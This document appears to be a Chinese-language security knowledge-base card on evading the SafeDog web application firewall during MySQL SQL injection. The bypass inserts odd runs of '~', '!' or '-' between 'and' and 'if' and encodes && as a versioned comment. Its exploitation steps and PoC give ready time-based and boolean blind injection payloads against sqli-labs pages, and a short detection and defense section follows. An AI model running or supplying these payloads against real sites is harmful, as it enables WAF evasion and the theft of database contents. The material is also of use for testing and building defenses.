---
id: web-generic-sqli-safedog-and-or-if-odd-special-char-bypass
title: 安全狗 and/or+if 组合过滤绕过：在 and 与 if 之间插入奇数个特殊字符（~~~ / !!! / ---）
type: scenario
domain: web
path: web/generic/sqli
technique: safedog-and-or-if-odd-special-char-bypass
tags:
- sqli
- mysql
- waf-bypass
- safedog
- blind
- special-character
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1194
  verified_at: '2026-12-13T22:50:44+08:00'
  notes: 已按原文文字核对（证据截图均为外部图床未下载）：and/or+if 间插奇数个特殊字符、~~~延时10秒现象、/*!%26%26*/写&&、Less-9/Less-8 payload 均与原文一致；已删去原文未给出的延时成因推测；4.0.2655为测试版本未填affected_versions；未复测
url: /docs/web/generic/sqli/web-generic-sqli-safedog-and-or-if-odd-special-char-bypass/
draft: false
kb_aliases:
- 安全狗 and if 绕过
- and~~~if
- and!!!if
- and---if
- 奇数字符绕过安全狗
---

## 一句话结论

安全狗会拦截 `and if`/`or if` 连续字样（`xx` 为 and 或 or），在 `and`/`or` 与 `if` 之间插入奇数个特殊字符（如 `~~~`、`!!!`、`---`）后规则不再命中，而 MySQL 仍能把该表达式解析执行，从而继续时间盲注/bool 盲注；同一过滤层上还可用 `/*!%26%26*/` 代替 `&&`，让 bool 盲注可带引号。

## 原理

- 安全狗的规则按「`and`/`or` + 空白 + `if`」这类连续字面量做正则匹配；`and if(`、`and/**/if(` 等常见混淆仍被覆盖（原文实测无论怎么在中间加注释都拦截）。
- 在 `and` 与 `if` 之间插入**奇数个**特殊符号后放行：`and~~~if(...)`、`and!!!if(...)`、`and---if(...)` 均通过。MySQL 端 `~~~x` 是多重按位取反（两次取反抵消、奇数次等于一次取反）、`!!!x` 是多重逻辑非、`---` 是连续一元负号，整体仍是合法表达式，`if()` 条件照常求值；WAF 的正则则因字符插入失配。
- 原文观察到用 `~~~` 时设定的 5 秒延时实际变成 10 秒，原文称暂未找到原理，属实测现象，不影响「规则失配、SQL 可执行」的结论。
- 同一过滤层的补充写法：`&&` 写成 MySQL 版本注释 `/*!%26%26*/` 可避开对 `&&` 的识别，使 bool 盲注表达式能带引号比较（原文 `substr(unhex(hex(user/**/(/**/))),2,1)='o'` 通过）。
- 报错/联合注入的注释变形（`union all%23%0a select`、`/*!11440updatexml*/` 等）另有既有卡覆盖，本卡只讨论 `xx if` 过滤层。

## 触发条件

- MySQL/MariaDB 注入点，WAF 为安全狗 4.0.2655（原文测试版本）或对 `and/or + if` 做连续字面量匹配的相近版本。
- 盲注场景需要可观测的时间或布尔差异；`if()` 条件可控。
- 原文在 sqli-labs Less-9（时间盲注）与 Less-8（bool 盲注）上测试。

## 利用步骤

1. 基线确认：`?id=1' and if((substr(...)),sleep(5),1)--+` 被拦截。
2. 在 and 与 if 之间插入奇数个特殊字符：`?id=1' and~~~if((substr((select hex(user/**/(/*!*/))),1,1)>01),sleep/**/(/*!2*/),1)--+`，观察响应时间判断条件真假；`and!!!if`、`and---if` 同理可替换。
3. 逐位遍历（库名/表名用 hex 编码避免引号，如 `0x7365637572697479` 表示 security），按响应时间提取数据。
4. bool 盲注改用 `/*!%26%26*/` 写 `&&`，即可带引号比较：`?id=1' /*!%26%26*/ substr(unhex(hex(user/**/(/**/))),2,1)='o'--+`。
5. 需要 union/报错注入时按既有卡换用注释/版本注释变形。

## PoC

```http
# 时间盲注：and 与 if 之间插 ~~~（!!! / --- 同理）
GET /sqli-labs/Less-9/?id=1' and~~~if((substr((select hex(user/**/(/*!*/))),1,1)>01),sleep/**/(/*!2*/),1)--+ HTTP/1.1
Host: target

# bool 盲注：&& 写成版本注释，可带引号
GET /sqli-labs/Less-8/?id=1' /*!%26%26*/ substr(unhex(hex(user/**/(/**/))),2,1)='o'--+ HTTP/1.1
Host: target
```

原文称以上 payload 在安全狗 4.0.2655 上实测未拦截（`~~~` 版本延时 10 秒）；证据截图托管在外部图床，本库未留存。

## 变体与关联

- 插入的特殊字符可换其它奇数个「MySQL 可解析为运算符、WAF 正则不识别」的符号；核心是保持 SQL 语义合法并破坏 `and/or` 与 `if` 的邻接。
- 安全狗注释/版本注释/`#` 截断类绕过见 [[web-generic-sqli-safedog-inline-comment-newline-info-schema]] 与 [[web-generic-sqli-safedog-comment-parser-differential-regexp]]；本卡补充 `xx if` 过滤层的特殊字符向量。
- 云锁版本注释拆关键字见 [[web-generic-sqli-yunsuo-versioned-comment-nested-keyword-split-bypass]]；MSSQL 安全狗 `%1e` 分隔符见 [[web-generic-sqli-mssql-safedog-0x1e-separator-bypass]]。
- 长度型绕过（云锁垃圾数据填充）见 [[web-generic-sqli-yunsuo-garbage-padding-length-bypass]]。

## 检测与防御

- 防御：WAF 不依赖 `and\s+if` 这类邻接正则，改用 SQL 词法/语法解析并对运算符做归一化；对 `and`/`or` 后连续非空白特殊字符的表达式告警。
- 检测：日志中出现 `and~~~`、`and!!!`、`and---` 等连续特殊字符接 `if(`、`/*!%26%26*/` 等形态；同一来源高频盲注型请求与异常延时。
- 边界：针对 2020 年前后安全狗规则；新版规则库可能已覆盖，实战需重新测试。
